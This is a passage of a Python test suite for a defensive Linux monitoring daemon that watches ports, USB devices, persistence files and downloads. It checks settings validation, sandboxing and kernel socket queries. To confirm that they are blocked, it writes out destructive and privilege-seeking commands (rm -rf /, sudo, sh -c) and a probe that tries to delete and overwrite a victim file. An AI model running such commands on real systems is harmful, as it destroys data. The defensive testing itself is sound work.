    (b.bin / "notify-send").unlink()
    b.usb("1-2", "16c0:0487", "Cable", (3, 1, 1))
    ok(len(b.look("usb")) == 1 and "retry" not in b.shows.reply, "without notify-send it is written down, and not tried for ever")

    # ══ 8 · settings ═════════════════════════════════════════════════════════════════════════════════════════════
    print("\n8  settings")
    b = new_box("conf")
    conf = b.home / ".config/nyxus/shield.json"
    for text, words in (("{broken", "not valid JSON"), ("[]", "should be a group"), ("[" * 100000, "not valid JSON"), ('{"ports": 5}', "ports should be a group"), ('{"ports": {"enabled": "no"}}', "ports.enabled should be true or false"),
                        ('{"portz": {}}', "portz is not a setting"), ('{"ports": {"every_seconds": 0}}', "every_seconds should be"), ('{"ports": {"every_seconds": true}}', "every_seconds should be"),
                        ('{"allow": {"ports": ["tcp/abc"]}}', "tcp/abc"), ('{"allow": {"usb": [3]}}', "list of texts"), ('{"notify": "loud"}', "notify should be"), ('{"downloads": {"folder": 3}}', "should be a text")):
        conf.write_text(text)
        got, notes = S.settings(b.sy)
        ok(all(got[k]["enabled"] for k in S.WATCHERS) and got["ports"]["every_seconds"] == 2 and any(words in n for n in notes), f"{text[:44]}: every watcher stays on, and it is said")
    exact = {"[]": ["the file should be a group in { }; the built-in values are in use"], '{"allow": {"ports": "8080"}}': ["allow.ports should be a list of texts"], '{"allow": {"usb": {}}}': ["allow.usb should be a list of texts"], '{"allow": 1}': ["allow should be a group in { }; the built-in values are in use"],
             '{"allow": {"ports": ["99999", "8000"], "usb": ["046d:c52b", "x"]}}': ["allow.ports: 99999: a port is a number from 1 to 65535", "allow.usb: x: a USB device is written like 046d:c52b (lsusb shows it)"], '{"notify": "info"}': ["notify should be notice, warning, critical or off"],
             '{"cooldown_minutes": -1}': ["cooldown_minutes should be a number in range"], '{"cooldown_minutes": 10081}': ["cooldown_minutes should be a number in range"], '{"ports": {"every_seconds": 301}}': ["ports.every_seconds should be a number in range"]}
    good = [{"notify": w} for w in ("notice", "warning", "critical", "off")] + [{"cooldown_minutes": n} for n in (0, 10080)] + [{"ports": {"every_seconds": n}} for n in (1, 300)] + [{"allow": {"ports": ["8000", "udp/*:game"], "usb": ["046d:c52b"], "persistence": ["~/x"]}}]
    wrong = []
    for text, notes in [*exact.items(), *((json.dumps(g), []) for g in good)]:
        conf.write_text(text)
        got, said = S.settings(b.sy)
        want = json.loads(json.dumps(S.DEFAULTS))
        for k, v in json.loads(text).items() if not notes else []:
            want[k] = {**want[k], **v} if isinstance(v, dict) else v
        if "99999" in text:
            want["allow"].update(ports=["8000"], usb=["046d:c52b"])
        wrong += [text] if (got, said) != (want, notes) else []
    ok(wrong == [], f"what is right in the settings is used, what is wrong is left as it was, and nothing else is said {wrong or ''}")
    if ME:
        conf.chmod(0)
        ok(S.settings(b.sy) == (S.DEFAULTS, ["it is there but could not be read; the built-in settings are in use"]), "a settings file that cannot be read is said")
        conf.chmod(0o600)
    conf.write_text('{"downloads": {"folder": 3}}')
    b.work(lambda g: g.lane_setup())
    ok([e["what"] for e in b.state()["alerts"]] == ["settings"] and len(b.toasts()) == 1, "a mistake in the settings is an alert")
    conf.write_text('{"notify": "warning", "cooldown_minutes": 5, "usb": {"enabled": false}}')
    b.work(lambda g: g.lane_setup())
    ok(b.state()["alerts"] == [], "corrected, the alert closes")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    ok(b.look("usb") == [] and b.state()["watchers"]["usb"] == {"enabled": False, "ok": True, "note": "off in the settings", "open": 0}, "a watcher that is switched off is off, and says so")
    asked = []
    b.sy.names = lambda path: asked.append(path) or []
    b.look("usb")
    del b.sy.names
    ok(asked == [], "and does not even look")
    conf.write_text("{}")
    ok(len(b.look("usb")) == 1, "switched on again, it reports what came in the meantime")
    was = conf.read_bytes()
    b.cli("once"), b.cli("allow", "--port", "1")
    ok(conf.read_bytes() == was, "the tool never writes the settings file")
    b = new_box("conf-off", "ports", "usb")
    conf = b.home / ".config/nyxus/shield.json"
    b.listen("tcp", "0.0.0.0", 8000, "python3"), b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    found = {e["kind"]: e["id"] for e in b.look("ports", "usb")}
    b.toasts()
    conf.write_text('{"ports": {"enabled": false}, "usb": {"enabled": false}}')
    b.look("ports", "usb")
    kept = {e["kind"]: e["id"] for e in b.state()["alerts"]}
    ok(len(found) == 2 and kept == found and b.cli("status")[1].count("off, 1 to look at") == 2, "switching a watcher off does not hide what it has found")
    b.close(8000)
    conf.write_text("{}")
    ok(b.look("ports", "usb") == [] and b.toasts() == [] and [e["id"] for e in b.state()["alerts"]] == [found["usb"]],
       "switched on again it goes on from there: what has ended meanwhile is closed, the rest is still open, and nothing is shown twice")

    # ══ 9 · it can only watch ════════════════════════════════════════════════════════════════════════════════════
    print("\n9  it can only watch")
    source = TOOL.read_text()
    tree = ast.parse(source)
    imported = {a.name.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names} | {n.module.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)}
    ok(imported <= set(sys.stdlib_module_names), "standard library only")
    ok(not imported & {"socket", "ssl", "http", "urllib", "ftplib", "smtplib", "telnetlib", "xmlrpc", "asyncio", "requests", "socketserver", "webbrowser"}, "no network module is ever imported")

    def called(n):
        parts, f = [], n.func
        while isinstance(f, ast.Attribute):
            parts.append(f.attr)
            f = f.value
        return ".".join(reversed(parts + [f.id if isinstance(f, ast.Name) else "?"]))

    inside = {}
    for fn in (n for n in ast.walk(tree) if isinstance(n, ast.FunctionDef)):
        for n in ast.walk(fn):
            if isinstance(n, ast.Call):
                inside.setdefault(called(n), set()).add(fn.name)
    never = {"os.remove", "os.unlink", "os.rmdir", "os.removedirs", "os.system", "os.popen", "os.truncate", "os.chmod", "os.chown", "os.link", "os.symlink", "os.setuid", "os.seteuid", "os.rename", "shutil.rmtree", "shutil.move",
             "os.posix_spawn", "os.spawnv", "subprocess.Popen", "subprocess.call", "subprocess.check_output", "subprocess.check_call", "eval", "__import__"}
    ok(not never & set(inside) and "shutil" not in imported, "nothing is deleted, moved away, re-owned or run through a shell anywhere in it")
    ok(inside["subprocess.run"] == {"run"}, "programs are started in one place only")
    ok(inside["os.replace"] == {"write", "log", "__enter__"}, "only its own files are ever replaced")
    stops = {fn.name for fn in ast.walk(tree) if isinstance(fn, ast.FunctionDef) for n in ast.walk(fn) if isinstance(n, ast.Attribute) and n.attr in ("kill", "killpg", "terminate", "send_signal", "pidfd_send_signal")}
    ok(stops == {"finish"} and inside["os.fork"] == {"spawn", "cmd_once"} and "ptrace(" not in source, "only a process it forked itself is ever stopped")
    ok(inside["os.execv"] == {"start_small"} and "exec" not in inside, "it only ever becomes itself")
    ok(re.findall(r"\.socket\((\d+)", source) == ["16"] and ".connect(" not in source, "the only sockets it opens are to the kernel (family 16, netlink)")
    ok(set(S.ALLOWED) == {"notify-send", "systemctl", "nyxus-shield", "clamdscan", "clamscan"} and S.ALLOWED["systemctl"] == ("is-active", "nyxus-lockdown"), "the programs it may start are these five, and systemctl gets one question")
    b = Box("safe")
    for cmd in (["sudo", "id"], ["pkexec", "id"], ["sh", "-c", "id"], ["rm", "-rf", "/"], ["systemctl", "stop", "x"], ["systemctl", "is-active", "sshd"], ["clamscan", "--remove", "/x"], ["clamscan", "--no-summary", "--stdout", "--", "--remove=yes"],
                ["nyxus-shield", "lockdown", "--plan"], ["notify-send", "hi"], ["curl", "x"]):
        try:
            b.sy.run(cmd)
            ok(False, f"{' '.join(cmd)} was run")
        except PermissionError:
            pass
    ok(True, "sudo, pkexec, a shell, clamscan --remove and the like raise instead of running")
    known = {id(c) for n in tree.body if isinstance(n, ast.Assign) and getattr(n.targets[0], "id", "") in ("IN_FRONT", "CODE_BEHIND_C") for c in ast.walk(n.value)}      # words it recognises in other people's scripts
    asks = [n.value for n in ast.walk(tree) if isinstance(n, ast.Constant) and isinstance(n.value, str) and id(n) not in known and re.match(r"\s*(sudo|pkexec|doas|run0|su)\b", n.value)]
    ok(asks == [] and len(known) > 10, "it never asks to become root" + "".join(f" [{x[:40]}]" for x in asks))
    ok(S.System({"HOME": "/home/user", "XDG_STATE_HOME": "relative", "XDG_CONFIG_HOME": ""}).state == "/home/user/.local/state/nyxus/shield", "a relative XDG folder is ignored, as the standard says")
    b.standin("notify-send", "/usr/bin/env > \"${0%/*}/env\"")
    S.System({**b.env, "LD_PRELOAD": "/x", "SECRET": "1", "BASH_ENV": "/x"}).run(["notify-send", "--app-name", "Nyxus Shield", "x"])
    got = (b.bin / "env").read_text()
    ok("SECRET" not in got and "LD_PRELOAD" not in got and "BASH_ENV" not in got and f"PATH={b.bin}" in got, "a program it starts gets a short, clean environment")
    ok(S.System({"HOME": "/home/user"}).tool("nyxus-no-such-tool") == "" and "PATH" not in source.split("def tool")[1].split("def run")[0].replace("TRUSTED_PATH", "").replace("your PATH", ""), "and is looked for in the system's own folders, never in PATH")
    b = Box("held")
    victim, mine = b.put(b.home / "victim.txt", "precious"), b.dir / "mine"
    mine.mkdir()
    (b.dir / "bus").mkdir(), (b.dir / "bus-allowed").mkdir()
    desks = [socket.socket(socket.AF_UNIX) for _ in range(3)]
    for s, where in zip(desks, (str(b.dir / "bus/s"), str(b.dir / "bus-allowed/s"), f"\0{b.dir}/bus")):
        s.bind(where)
        s.listen()
    PROBE = """
import importlib.machinery, importlib.util, json, os, signal, socket, subprocess, sys
tool, victim, mine, boss, desk, role = sys.argv[1:]
loader = importlib.machinery.SourceFileLoader("t", tool)
S = importlib.util.module_from_spec(importlib.util.spec_from_loader("t", loader))
sys.dont_write_bytecode = True
loader.exec_module(S)
held, got = S.hold([mine], None if role == "talks" else [desk + "-allowed"]), {}
def attempt(name, what):
    try:
        what()
        got[name] = "done"
    except PermissionError:
        got[name] = "refused"
    except OSError as e:
        got[name] = e.strerror
inet = lambda kind: socket.socket(socket.AF_INET, kind)
attempt("read", lambda: open(victim).read())
attempt("keep its own notes", lambda: (open(mine + "/a", "w").write("x"), os.replace(mine + "/a", mine + "/b")))
attempt("/dev/null", lambda: open(os.devnull, "w").write("x"))
attempt("write", lambda: open(victim, "a"))
attempt("empty", lambda: os.truncate(victim, 0))
attempt("delete", lambda: os.unlink(victim))
attempt("rename", lambda: os.rename(victim, victim + "2"))
attempt("make a file", lambda: open(victim + "3", "w"))
attempt("make a folder", lambda: os.mkdir(victim + "4"))
attempt("tcp connect", lambda: inet(socket.SOCK_STREAM).connect(("127.0.0.1", 9)))
attempt("tcp listen", lambda: inet(socket.SOCK_STREAM).bind(("127.0.0.1", 0)))
attempt("udp send", lambda: inet(socket.SOCK_DGRAM).sendto(b"x", ("127.0.0.1", 9)))
attempt("signal", lambda: os.kill(int(boss), 0))
attempt("the desktop", lambda: socket.socket(socket.AF_UNIX).connect(desk + "/s"))
attempt("the virus scanner", lambda: socket.socket(socket.AF_UNIX).connect(desk + "-allowed/s"))
attempt("a hidden socket", lambda: socket.socket(socket.AF_UNIX).connect("\\0" + desk))
subprocess.run(["/bin/sh", "-c", 'rm -rf "$1"; echo gone > "$1"', "sh", victim], stderr=subprocess.DEVNULL)
got["privileges"] = [ln.split()[1] for ln in open("/proc/self/status") if ln.startswith("NoNewPrivs")][0]
print(json.dumps([held, got]))
"""
    HELD = []
    for role in ("talks", "reads"):
        r = subprocess.run([sys.executable, "-IS", "-c", PROBE, str(TOOL), str(victim), str(mine), str(os.getpid()), str(b.dir / "bus"), role], capture_output=True, text=True, timeout=60)
        HELD, got = json.loads(r.stdout or "[[], {}]")
        if not HELD:
            print("  --   this kernel has no Landlock: only the tool's own rules were tested " + r.stderr[-300:])
            continue
        want = {k: "refused" for k in ("write", "empty", "delete", "rename", "make a file", "make a folder")} | {k: "done" for k in ("read", "keep its own notes", "/dev/null", "the virus scanner")} | {"privileges": "1"}
        want |= {k: "refused" for k, right in (("tcp connect", "tcp"), ("tcp listen", "tcp"), ("udp send", "udp"), ("signal", "signals")) if right in HELD}
        want |= {k: "done" if role == "talks" else "refused" for k in ("the desktop", "a hidden socket") if role == "talks" or "sockets" in HELD}
        ok(all(got[k] == v for k, v in want.items()), ("what reads files" if role == "reads" else "what shows the notifications") + f" is held by the kernel ({', '.join(HELD)}): it can "
           + ("read, keep its notes and ask the virus scanner" if role == "reads" else "also talk to the desktop") + ", and nothing else" + "".join(f" [{k}: {got[k]}]" for k, v in want.items() if got[k] != v))
        ok(victim.read_text() == "precious" and sorted(p.name for p in b.home.iterdir()) == [".config", "Downloads", "victim.txt"], "nor can a program it starts: rm -rf leaves the file as it was")
    for s in desks:
        s.close()
    ok({fn.name for fn in ast.walk(tree) if isinstance(fn, ast.FunctionDef) for n in ast.walk(fn) if isinstance(n, ast.Constant) and n.value == "notify-send"} == {"send"} and inside["g.send"] | inside["self.send"] == {"cmd_once", "lane_toasts"},
       "only the process that reads nothing from outside starts notify-send")
    b.standin("notify-send", '/usr/bin/grep NoNewPrivs /proc/self/status > "${0%/*}/privileges"')
    b.look("usb")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    b.cli("once", "--notify")
    ok((b.bin / "privileges").read_text().split()[-1] == "1", "nothing it starts can become root, not even through sudo: the kernel keeps no_new_privs for all of them")
    real_euid = os.geteuid
    try:
        os.geteuid = lambda: 0
        root = S.System(b.env)
        with contextlib.redirect_stderr(io.StringIO()) as err:
            rc = S.daemon(root)
        ok(rc == 1 and "does not run as root" in err.getvalue() and root.root == root.bin == "", "as root the daemon refuses, and the test hooks are ignored")
    finally:
        os.geteuid = real_euid

    # older kernels know less of it: what each of them is asked for, and what is said about it
    class Kernel:
        def __init__(self, *known):
            self.known, self.rules, self.wants = known, {}, None

        def syscall(self, number, first, *more):
            if number == 444:                                                                                          # landlock_create_ruleset(wants, size, 0)
                self.wants = [w * (more[0] > 8 * n) for n, w in enumerate(S.struct.unpack("=QQQ", first))]
                return -1 if any(w & ~k for w, k in zip(self.wants, self.known)) else os.open(os.devnull, os.O_RDONLY)
            if number == 445:                                                                                          # landlock_add_rule(rules, 1, (rights, folder), 0)
                rights, at = S.struct.unpack("=Qi", more[1])
                path = os.readlink(f"/proc/self/fd/{at}")
                assert more[0] == 1 and rights and not rights & ~self.wants[0] and (os.path.isdir(path) or not rights & ~0x1c007), (path, rights)
                self.rules[path] = rights
            return 0

        def prctl(self, *a):
            self.promise = a

    b = Box("kernels")
    write, clamd, real, wrong = str(b.home), str(b.run), S.libc, []
    FILES, TRUNCATE, REACH = 0x1ff2, 0x4000, 0x10000
    for name, known, change, held in (("5.13", (0x1fff, 0, 0), FILES, "files"), ("5.19", (0x3fff, 0, 0), FILES | 0x2000, "files"), ("6.2", (0x7fff, 0, 0), FILES | 0x6000, "files"), ("6.7", (0x7fff, 3, 0), FILES | 0x6000, "files tcp"),
                                      ("6.10", (0xffff, 3, 0), FILES | 0x6000, "files tcp"), ("6.12", (0xffff, 3, 3), FILES | 0x6000, "files tcp signals"), ("newer", (0x1ffff, 3, 3), FILES | 0x6000, "files sockets tcp signals"),
                                      ("newest", (0x1ffff, 15, 3), FILES | 0x6000, "files sockets tcp udp signals"), ("without it", (0, 0, 0), 0, "")):
        before = len(os.listdir("/proc/self/fd"))
        try:
            reads, talks = Kernel(*known), Kernel(*known)
            S.libc = lambda: reads
            got = S.hold([write, write + "/not-there"], [clamd])
            S.libc = lambda: talks
            shows = S.hold([write], None)
        finally:
            S.libc = real
        rules = {os.devnull: 2 | change & TRUNCATE, write: change} if change else {}
        want = (held.split(), {**rules, **({clamd: REACH} if "sockets" in held else {})}, [x for x in held.split() if x != "sockets"], rules)
        said = (got, reads.rules, shows, talks.rules)
        if said != want or talks.wants[2] & 1 or len(os.listdir("/proc/self/fd")) != before or (change and reads.promise[:2] != (38, 1)):
            wrong.append(f"{name}: {said}")
    ok(wrong == [], "each kernel since 5.13 is asked for all that it knows, and nothing else is said" + "".join(f" [{x}]" for x in wrong))
    calls, real, on = [], S.hold, {**S.DEFAULTS, "downloads": {**S.DEFAULTS["downloads"], "clamav": True}}
    try:
        S.hold = lambda writable, sockets=(): calls.append((writable, sockets)) or ["files"]
        env = {"HOME": str(b.home), "XDG_RUNTIME_DIR": str(b.run)}
        for conf, talks in ((None, False), (S.DEFAULTS, False), (S.DEFAULTS, True), (on, False), (on, True)):
            sy = S.System(env)
            sy.hold(conf, talks)
            sy.hold(on, True)                                                                                          # once is for good
    finally:
        S.hold = real
    state, scratch = str(b.home / ".local/state/nyxus/shield"), str(b.run / "nyxus-shieldd")
    ok(calls == [([], []), ([state], []), ([state], None), ([state, scratch], ["/run/clamav"]), ([state, scratch], None)] and os.path.isdir(state) and os.stat(scratch).st_mode & 0o777 == 0o700,
       "--check may change nothing, a look its own folder; with ClamAV on also its scratch folder, and it may talk to clamd; what shows the notifications may talk to all")

    # ══ 10 · nyxus-shield ════════════════════════════════════════════════════════════════════════════════════════
    print("\n10 it agrees with nyxus-shield")
    N = module("nyxus_shield", repo / "bin/nyxus-shield")
    ok(S.TRUSTED_PATH == N.TRUSTED_PATH and S.EXPECTED == set(N.EXPECTED) and S.BROWSERS == N.BROWSERS and S.SCHEMA == N.SCHEMA, "the same folders, expected ports and browsers")
    ok("nyxus-lockdown" in N.System.UNITS, "Travel Mode is the same unit there")
    rng = random.Random(16)
    addrs = ["0.0.0.0", "127.0.0.1", "127.9.9.9", "::", "::1", "::ffff:127.0.0.1", "::ffff:10.1.2.3", "::ffff:0.0.0.0", "224.0.0.251", "239.255.255.250", "ff02::fb", "169.254.3.4", "fe80::1", "fec0::1", "febf::1", "192.168.7.5", "2001:db8::1", "240.0.0.1", "255.255.255.255", "fd00::1"]
    addrs += [str(ipaddress.ip_address(rng.getrandbits(32))) for _ in range(3000)] + [str(ipaddress.ip_address(rng.getrandbits(128))) for _ in range(500)]
    addrs += [str(net[0] + rng.randrange(min(net.num_addresses, 1 << 30))) for net in N.TAILNET for _ in range(200)] + [str(N.TAILNET[0][0] - 1), str(N.TAILNET[0][-1]), str(N.TAILNET[0][-1] + 1)]
    diff = [a for a in addrs if S.scope(ipaddress.ip_address(a).packed) != N.scope_of(a)]
    ok(not diff and S.scope(bytes(4), 1) == N.scope_of("0.0.0.0", "lo") == "loopback", f"{len(addrs)} addresses are called the same by both" + (f": {diff[:3]}" if diff else ""))

    class Shield(N.System):
        def run(self, cmd, timeout=6.0):
            return (0, 'tcp LISTEN 0 128 0.0.0.0:5000 0.0.0.0:* users:(("web",pid=4,fd=3)) uid:1000 ino:9 cgroup:/x\ntcp LISTEN 0 128 *:5001 *:* ino:8 cgroup:/system.slice/smb.service\n') if cmd[0] == "ss" else (127, "")

        def read(self, path):
            return None
    rep = N.ports_report(Shield("/home/user"))
    b = new_box("contract", "ports")
    b.put(b.bin / "shield.json", json.dumps(rep))
    b.listen("tcp", "0.0.0.0", 5000, "web")
    b.listen("tcp", "::", 5001, uid=0)
    got = {e["port"]: e for e in b.look("ports")}
    ok(set(got) == {5000, 5001} and got[5001]["unit"] == "smb" and got[5000]["firewall"] == rep["sockets"][0]["firewall"], "what nyxus-shield really prints is understood")
    ok(set(json.loads(json.dumps(rep["sockets"][0]))) >= {"proto", "addr", "port", "firewall", "unit", "expected"}, "and has every field that is read here")
    for _ in range(40):                                                    # sockets come and go; another run of this suite opens 400 at once
        before, mine, there, after = S.proc_net(""), S.ask_kernel(), S.proc_net(""), S.ask_kernel()
        if mine is None or after is None:
            break
        lost = (before.keys() & there.keys()) - mine.keys() | (mine.keys() & after.keys()) - there.keys()              # these were there all the time
        if not lost:
            break
        time.sleep(0.05)
    if mine is None or after is None:
        print("  --   the kernel does not answer sock_diag here: compared with nothing")
    else:
        ok(not lost and all(there.get(k, v)[0] == v[0] for k, v in mine.items()), f"asked directly, the kernel gives the list that /proc/net has: {len(mine)} sockets" + (f", but for {len(lost)}" if lost else ""))
        many = [socket.socket(socket.AF_INET, socket.SOCK_DGRAM) for _ in range(400)]                                  # on this computer only
        try:
            for x in many:
                x.bind(("127.0.0.1", 0))
            web, busy = socket.socket(), socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            many += [web, busy]
            web.setsockopt(socket.SOL_SOCKET, 25, b"lo\0")                                                             # SO_BINDTODEVICE
            web.bind(("127.0.0.1", 0))
            web.listen()
            busy.connect(("127.0.0.1", 9))                                                                             # sends nothing
            key = lambda x, name="udp": (name, bytes([127, 0, 0, 1]), x.getsockname()[1], os.fstat(x.fileno()).st_ino)
            mine, there, lo = S.ask_kernel(), S.proc_net(""), socket.if_nametoindex("lo")
            ok(all(mine.get(key(x)) == there.get(key(x)) == (os.getuid(), 0) for x in many[:400]), "a list too long for one answer is read to its end")
            ok(mine.get(key(web, "tcp")) == (os.getuid(), lo) and there.get(key(web, "tcp")) == (os.getuid(), 0) and S.scope(bytes(4), lo) == "loopback", "it says whose a socket is, and which network interface it keeps to")
            ok(key(busy) not in mine and key(busy) not in there, "a UDP socket that talks to one other only is not waiting for anybody")
        finally:
            for x in many:
                x.close()
        real = S.ask_kernel, S.proc_net
        try:
            S.ask_kernel, S.proc_net = lambda: {}, lambda root: 1 / 0
            ok(S.System({"HOME": "/home/user"}).listeners() == {}, "that nothing listens is an answer too: the slow way is not tried after it")
        finally:
            S.ask_kernel, S.proc_net = real

    pack, real, waits = S.struct.pack, S.netlink, S.select

    def kernel(*answers):                                                                                              # what is made of these answers
        ours, its = socket.socketpair(socket.AF_UNIX, socket.SOCK_SEQPACKET)
        with ours, its:
            for x in answers:
                its.send(x)
            S.netlink, S.select = lambda *a: os.dup(ours.fileno()), type("select", (), {"select": lambda r, w, x, t: waits.select(r, w, x, 0)})
            try:
                got = S.ask_kernel()
                ours.shutdown(socket.SHUT_WR)
                return got, [S.struct.unpack("=IHHIIBBBBI48x", x)[5:7] for x in iter(lambda: its.recv(200), b"")]
            finally:
                S.netlink, S.select = real, waits

    def row(addr, port, uid=1000, inode=7, iface=0, more=b""):                                                         # struct inet_diag_msg
        body = pack("=4B", 2 if len(addr) == 4 else 10, 10, 1, 1) + port.to_bytes(2, "big") + bytes(2) + addr.ljust(16, b"\0") + bytes(16) + pack("=I8x12xII", iface, uid, inode) + more
        return pack("=IHHII", 16 + len(body), 20, 2, 1, 0) + body + bytes(-len(body) % 4)
    over, six = pack("=IHHIII", 20, 3, 2, 1, 0, 0), bytes(15) + b"\1"
    got, asked = kernel(row(bytes(4), 80, 0, 11) + row(bytes([10, 0, 0, 1]), 65535, 1000, 12, 3, b"abc") + row(bytes(4), 81), row(bytes(4), 82) + over, row(six, 443) + over, over, over)
    ok(got == {("tcp", bytes(4), 80, 11): (0, 0), ("tcp", bytes([10, 0, 0, 1]), 65535, 12): (1000, 3), ("tcp", bytes(4), 81, 7): (1000, 0), ("tcp", bytes(4), 82, 7): (1000, 0), ("tcp", six, 443, 7): (1000, 0)}, f"several in one answer, and answers in several pieces: {len(got or ())} sockets")
    ok(asked == [(2, 6), (10, 6), (2, 17), (10, 17)], "it asks about TCP and UDP, IPv4 and IPv6")
    got = [kernel(*x)[0] for x in ((pack("=IHHIIi", 92, 2, 0, 1, 0, -13) + bytes(72), over, over, over, over), (row(bytes(4), 80)[:60],), (pack("=IHHII", 60, 20, 2, 1, 0) + bytes(44),), (row(bytes(4), 80),), (row(bytes(4), 80) + over,), (over, over, over))]
    ok(got == [None] * 6, "an error, half an answer or none is no list: then /proc/net is read")
    before = os.listdir("/proc/self/fd")
    fds = [S.netlink(4), S.netlink(15, 1), S.netlink(99)]
    if min(fds[:2]) >= 0:
        with socket.socket(fileno=fds[1]) as x, socket.socket(fileno=fds[0]):
            ok(x.getsockname()[1] == 1 and x.family == 16, "it hears the kernel's own messages about devices, and nobody else's")
    ok(fds[2] == -1 and (not os.getuid() or S.netlink(9, 1) == -1) and len(os.listdir("/proc/self/fd")) == len(before), "a socket that the kernel refuses (the audit log's messages are for root) is none, and nothing of it is left open")
    try:
        S.netlink = lambda *a: -1
        ok(S.ask_kernel() is None, "where no such socket is allowed there is no answer")
    finally:
        S.netlink = real

    # ══ 11 · the real daemon ═════════════════════════════════════════════════════════════════════════════════════
    print("\n11 the real daemon")

    def field(pid, name):
        return next((ln.split()[1] for ln in open(f"/proc/{pid}/status") if ln.startswith(name + ":")), "0")

    def until(what, seconds=20.0):
        end = time.monotonic() + seconds
        while time.monotonic() < end:
            try:
                if got := what():
                    return got
            except (OSError, ValueError, KeyError, IndexError, StopIteration):
                pass
            time.sleep(0.05)
        return None

    class Daemon:
        def __init__(self, b, before=(), **env):
            self.b, self.err = b, open(b.dir / "daemon.err", "ab+")
            self.p = subprocess.Popen([*before, sys.executable, "-IS", str(TOOL), "--daemon"], env={**b.env, **env}, stdin=subprocess.DEVNULL, stdout=self.err, stderr=self.err)

        def ready(self):
            return until(lambda: len(self.b.state()["watchers"]) == 4 and self.b.state()["daemon"]["running"])

        def alert(self, seconds=20.0, **want):
            return until(lambda: next(e for e in self.b.state()["alerts"] if all(e.get(k) == v or (k == "path" and e.get(k, "").endswith(v)) for k, v in want.items())), seconds)

        def stop(self, sig=signal.SIGTERM):
            if self.p.poll() is None:
                self.p.send_signal(sig)
            try:
                return self.p.wait(10)
            except subprocess.TimeoutExpired:
                self.p.kill()
                return "it had to be killed"

        def said(self):
            self.err.seek(0)
            return self.err.read().decode()

    b = Box("live")
    b.usb("1-1", "046d:c52b", "Receiver", (3, 1, 1))
    b.listen("tcp", "0.0.0.0", 22, uid=0)
    d = Daemon(b)
    try:
        ok(d.ready(), "it starts, and looks at everything once")
        st = json.loads(b.cli("status", "--json")[1])["daemon"]
        ok(st["pid"] == d.p.pid and st["held"] == HELD, "status names the process that runs, and what the kernel holds it to")
        ok("the kernel does not let what reads your files change them" in b.cli("status")[1] if HELD else "has no Landlock" in b.cli("status")[1], "in words too")
        rc, _, err = b.cli("--daemon")
        ok(rc == 3 and "already running" in err and d.p.poll() is None, "a second one does not start: exit 3")
        until(lambda: not (pathlib.Path(f"/proc/{d.p.pid}/task/{d.p.pid}/children").read_text().split()))
        rss, floor = int(field(d.p.pid, "VmRSS")) / 1024, 0.0
        bare = subprocess.Popen([sys.executable, "-IS", "-c", "import time; print(1, flush=True); time.sleep(30)"], stdout=subprocess.PIPE)
        bare.stdout.read(1)
        floor = int(field(bare.pid, "VmRSS")) / 1024
        bare.kill(), bare.wait()
        ok(rss < max(15.0, floor + 5.5), f"it takes {rss:.1f} MB of memory (an empty Python takes {floor:.1f} MB)" + ("" if rss < 15 else ": over 15 MB only because this Python alone is bigger than the system's"))
        hz = os.sysconf("SC_CLK_TCK")

        def spent():
            f = open(f"/proc/{d.p.pid}/stat").read().rsplit(")", 1)[1].split()
            return sum(int(x) for x in f[11:15]) / hz

        time.sleep(1.5)
        t0, c0, sw = time.monotonic(), spent(), int(field(d.p.pid, "voluntary_ctxt_switches"))
        written = {p.name: (p.stat().st_mtime_ns, p.stat().st_ino) for p in (b.home / ".local/state/nyxus/shield").iterdir()}
        time.sleep(6)
        idle, wakes = (spent() - c0) / (time.monotonic() - t0), (int(field(d.p.pid, "voluntary_ctxt_switches")) - sw) / (time.monotonic() - t0)
        ok(idle < 0.02 and wakes < 3, f"idle, it takes {idle * 100:.2f}% of one core and wakes up {wakes:.1f} times a second")
        ok(written == {p.name: (p.stat().st_mtime_ns, p.stat().st_ino) for p in (b.home / ".local/state/nyxus/shield").iterdir()}, "idle, it writes nothing to the disk")

        t0 = time.monotonic()
        b.put(b.home / ".config/autostart/new.desktop", "[Desktop Entry]\nExec=/opt/new\n")
        ok(d.alert(kind="persistence", path="new.desktop"), f"a new autostart entry, in a folder that was not there before: an alert after {time.monotonic() - t0:.1f} s")
        t0 = time.monotonic()
        b.put(b.home / ".zshrc", "alias a=b\n")
        ok(d.alert(9, kind="persistence", path=".zshrc"), f"a shell start file that was not there before: {time.monotonic() - t0:.1f} s")
        t0 = time.monotonic()
        b.listen("tcp", "0.0.0.0", 8000, "python3")
        ok(d.alert(kind="ports", port=8000), f"a new listener: {time.monotonic() - t0:.1f} s")
        t0 = time.monotonic()
        b.put(b.home / "Downloads/invoice.pdf.desktop", "[Desktop Entry]\nExec=x\n")
        ok(d.alert(kind="downloads", path="invoice.pdf.desktop"), f"a bad download: {time.monotonic() - t0:.1f} s")
        t0 = time.monotonic()
        b.usb("1-9", "16c0:0486", "Cable", (3, 1, 1))
        ok(d.alert(kind="usb", usb_id="16c0:0486"), f"a new keyboard: {time.monotonic() - t0:.1f} s")
        b.put(b.home / "Downloads/pack/deep/photo.jpg.sh", "x")
        ok(d.alert(kind="downloads", path="deep/photo.jpg.sh"), "a file in a folder that was just unpacked")
        ok(until(lambda: len(b.toasts()) >= 1) and not (b.bin / "asked").read_text().replace("is-active nyxus-lockdown\n", ""), "they were shown, and systemctl was asked nothing else")
        b.close(8000)
        ok(until(lambda: not [e for e in b.state()["alerts"] if e["kind"] == "ports"]), "the listener goes away, and its alert with it")
        rc, _, _ = b.cli("allow", "--usb", "16c0:0486")
        ok(rc == 0 and until(lambda: not [e for e in b.state()["alerts"] if e["kind"] == "usb"]), "allow works while it runs")
        b.put(b.bin / "travel", "")
        b.listen("tcp", "0.0.0.0", 8500, "python3")
        b.usb("1-8", "0781:5581", "Drive", (8, 6, 80))
        got = d.alert(kind="ports", port=8500), d.alert(kind="usb", usb_id="0781:5581")
        ok([e and e["severity"] for e in got] == ["critical", "critical"], "it knows about Travel Mode: it asks before the kernel holds it, for then it cannot")
        (b.bin / "travel").unlink()
        b.close(8500)
        conf = b.home / ".config/nyxus/shield.json"
        conf.write_text('{"usb": {"enabled": false}}')
        ok(until(lambda: b.state()["watchers"]["usb"]["enabled"] is False), "new settings are taken over while it runs")
        conf.write_text('{"usb": {"enabl')
